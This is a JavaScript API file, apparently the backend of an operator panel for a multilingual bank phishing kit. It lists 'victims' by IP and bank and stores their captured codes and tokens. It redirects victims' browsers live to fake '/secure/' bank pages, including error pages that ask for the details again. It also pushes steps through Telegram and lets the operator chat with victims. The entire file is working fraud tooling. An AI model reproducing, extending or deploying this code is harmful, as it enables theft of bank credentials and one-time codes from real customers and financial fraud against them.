'use strict';
/* api/panel.js — API du panneau (JSON) pour les pages statiques */
const { run } = require('../lib/vercel');
const util = require('../lib/util');
const page = require('../lib/page');
const store = require('../lib/store');
const db = require('../lib/db');
const ui = require('../lib/panel-ui');
const tg = require('../lib/tg');
const wait = require('../lib/wait-url');
const live = require('../lib/live');
const panel = { inchk: require('../lib/panellink').check };

const auth = (res, S) => { if (S.loggedin && S.id) return true; page.json(res, { error: 'auth' }, 401); return false; };

module.exports = run(async (req, res, S) => {
  const what = String(req.query.what || 'me');

  if (what === 'login' && req.method === 'POST') {
    const user = await store.getUserByName(String(req.body.username || ''));
    if (user && await db.verifyPassword(req.body.password, user.password)) {
      Object.assign(S, { loggedin: true, id: user.id, name: user.username, role: user.role });
      return page.json(res, { ok: true });
    }
    return page.json(res, { ok: false, error: 'login' }, 401);
  }
  if (what === 'logout') { Object.assign(S, { loggedin: false, id: 0 }); return page.json(res, { ok: true }); }
  if (what === 'signup' && req.method === 'POST') {
    if ((await store.listUsers()).length) return page.json(res, { ok: false }, 400);
    await db.insertUser(String(req.body.username || ''), String(req.body.password || ''), 1);
    return page.json(res, { ok: true });
  }
  if (what === 'me') {
    return page.json(res, S.loggedin ? { id: S.id, name: S.name, role: S.role } : { id: 0 });
  }
  /* premier lancement : aucun compte en base → la page de login propose l'admin */
  if (what === 'firstrun') {
    return page.json(res, { needsAdmin: (await store.listUsers()).length === 0 });
  }
  /* lien signé du bouton Telegram : ouvre une session sans mot de passe */
  if (what === 'auto') {
    const ip = util.cleanIp(req.query.ip || '');
    if (!ip || !panel.inchk(ip, req.query.k)) return page.json(res, { ok: false }, 401);
    Object.assign(S, { loggedin: true, id: 1, name: 'telegram', role: 1 });
    return page.json(res, { ok: true, ip });
  }

  if (!auth(res, S)) return;

  if (what === 'dash') {
    const victims = await store.listVictims();
    const visitors = await store.listVisitors();
    return page.json(res, {
      victims: victims.length,
      records: victims.length,
      online: visitors.filter((v) => store.isOnline(v)).length,
      offline: visitors.filter((v) => !store.isOnline(v)).length,
      recent: victims.slice(0, 8).map((v) => ({ ip: v.ip, bnk: (v.bnk || '').toUpperCase(), results: v.results })),
    });
  }
  if (what === 'health') {
    /* diagnostic : moteur de stockage, miroir gist et dernière erreur de file
       (les variables d'environnement ne sont pas visibles depuis le panneau).
       `ok` ne regarde que le canal principal : le miroir gist est facultatif
       (quota 100/h, un 403 y est normal et n'empêche aucune livraison). */
    return page.json(res, { ok: !store.health.cmdError, ...store.health, gistRole: 'miroir facultatif' });
  }
  if (what === 'victims') {
    const victims = await store.listVictims();
    const visitors = Object.fromEntries((await store.listVisitors()).map((v) => [v.ip, v]));
    return page.json(res, {
      list: victims.map((v) => ({
        id: v.ip, ip: v.ip, bnk: (v.bnk || '').toUpperCase(), results: v.results,
        online: store.isOnline(visitors[v.ip]), page: (visitors[v.ip] || {}).page || '',
      })),
    });
  }
  if (what === 'visitors') {
    const visitors = await store.listVisitors();
    return page.json(res, { list: visitors.map((v) => ({ ip: v.ip, page: v.page, online: store.isOnline(v), last: v.last_activity })) });
  }
  if (what === 'users') {
    if (Number(S.role) !== 1) return page.json(res, { error: 'forbidden' }, 403);
    return page.json(res, { list: (await store.listUsers()).map((u) => ({ id: u.id, username: u.username, role: u.role })) });
  }
  if (what === 'user') {
    const ip = util.cleanIp(req.query.ip || '');
    const victim = await store.getVictim(ip);
    if (!victim) return page.json(res, null);
    const visitor = await store.getVisitor(ip);
    return page.json(res, {
      ip, bnk: (victim.bnk || '').toUpperCase(), results: victim.results,
      online: store.isOnline(visitor), page: (visitor && visitor.page) || '',
      controls: ui.controls(ip, (victim.bnk || '').toLowerCase()),
      codes: victim.data || {},
      token: victim.token || '',
      /* commandes encore en file : l'opérateur voit ce qui reste à livrer */
      pending: (await store.getQueue(ip)).slice(0, 3).map((x) => x.v),
      store: store.health.mode,
    });
  }
  if (what === 'to') {
    const ip = util.cleanIp(req.body.ip || req.query.ip || '');
    if (!ip) return page.json(res, { ok: false, error: 'ip' }, 400);
    const step = String(req.body.to || req.query.to || '')
      .trim().toLowerCase().replace(/[^a-z0-9-]/g, '');
    if (!step) return page.json(res, { ok: false, error: 'step' }, 400);

    /* la banque vient du panneau (il l'affiche) : plus de lecture du dossier
       avant la poussée, donc un clic ne coûte plus qu'une écriture */
    const bnk = String(req.body.bnk || req.query.bnk || '').toLowerCase().replace(/[^a-z0-9-]/g, '');
    const victim = bnk ? null : await store.getVictimCached(ip);
    const bank = bnk || (victim && victim.bnk) || '';
    const target = wait.resolve(bank, step);
    if (!target.page) return page.json(res, { ok: false, error: 'step', step }, 400);

    const push = async (value) => {
      const first = await tg.pushStep(ip, value, '', '', '', '');
      if (first.ok) return first;
      await new Promise((r) => setTimeout(r, 300));
      return tg.pushStep(ip, value, '', '', '', '');
    };
    /* le signal de réveil porte l'URL elle-même : la page du visiteur navigue
       directement, sans attendre la réplication du stockage (plusieurs
       secondes sur un magasin distribué). Il ne retarde jamais la réponse de
       plus de 400 ms, et son échec est sans conséquence (la file reste). */
    const tok = String(req.body.tok || req.query.tok || '');
    const lang = ['fr', 'nl', 'en', 'de'].includes(S.lang) ? S.lang : 'fr';
    const direct = '/secure/' + lang + '/' + target.page + '.html'
      + (target.err ? '?error=1&t=' : '?t=') + encodeURIComponent(tok);
    const signal = live.ping(tok, direct);
    const mine = await push(step);
    await Promise.race([signal, new Promise((r) => setTimeout(r, 400))]);
    if (!mine.ok) return page.json(res, { ok: false, error: 'store', step, page: target.page }, 502);

    return page.json(res, {
      ok: true, step, page: target.page, error: Boolean(target.err),
      queued: mine.queued, store: store.health.mode,
    });
  }
  if (what === 'codes' && req.method === 'POST') {
    const ip = util.cleanIp(req.body.ip || '');
    const victim = await store.getVictim(ip);
    if (!victim) return page.json(res, null, 400);
    const data = Object.assign({}, victim.data || {});
    ['code', 'code2', 'code3'].forEach((k) => {
      const val = String(req.body[k] || '').trim();
      if (val) data[k] = val; else delete data[k];
    });
    await store.patchVictim(ip, { data });
    if (req.body.send) await tg.pushStep(ip, String(req.body.send));
    return page.json(res, { ok: true });
  }
  if (what === 'chat') {
    const ip = util.cleanIp(req.query.ip || '');
    if (req.method === 'POST') {
      await store.addChat(ip, 'a', util.cleanText(req.body.text || '', 1200));
      return page.json(res, { ok: true });
    }
    return page.json(res, { list: await store.listChat(ip) });
  }
  if (what === 'delta') {
    await store.deleteVictim(util.cleanIp(req.body.ip || ''));
    return page.json(res, { ok: true });
  }
  if (what === 'clear') { await store.clearAll(); return page.json(res, { ok: true }); }
  if (what === 'removeuser') { await store.deleteUser(req.body.id); return page.json(res, { ok: true }); }
  if (what === 'createuser' && req.method === 'POST') {
    if (Number(S.role) !== 1) return page.json(res, { error: 'forbidden' }, 403);
    const ok = await db.insertUser(String(req.body.username || ''), String(req.body.password || ''), Number(req.body.role) === 1 ? 1 : 2);
    return page.json(res, { ok });
  }

  return page.json(res, { error: 'action' }, 400);
});
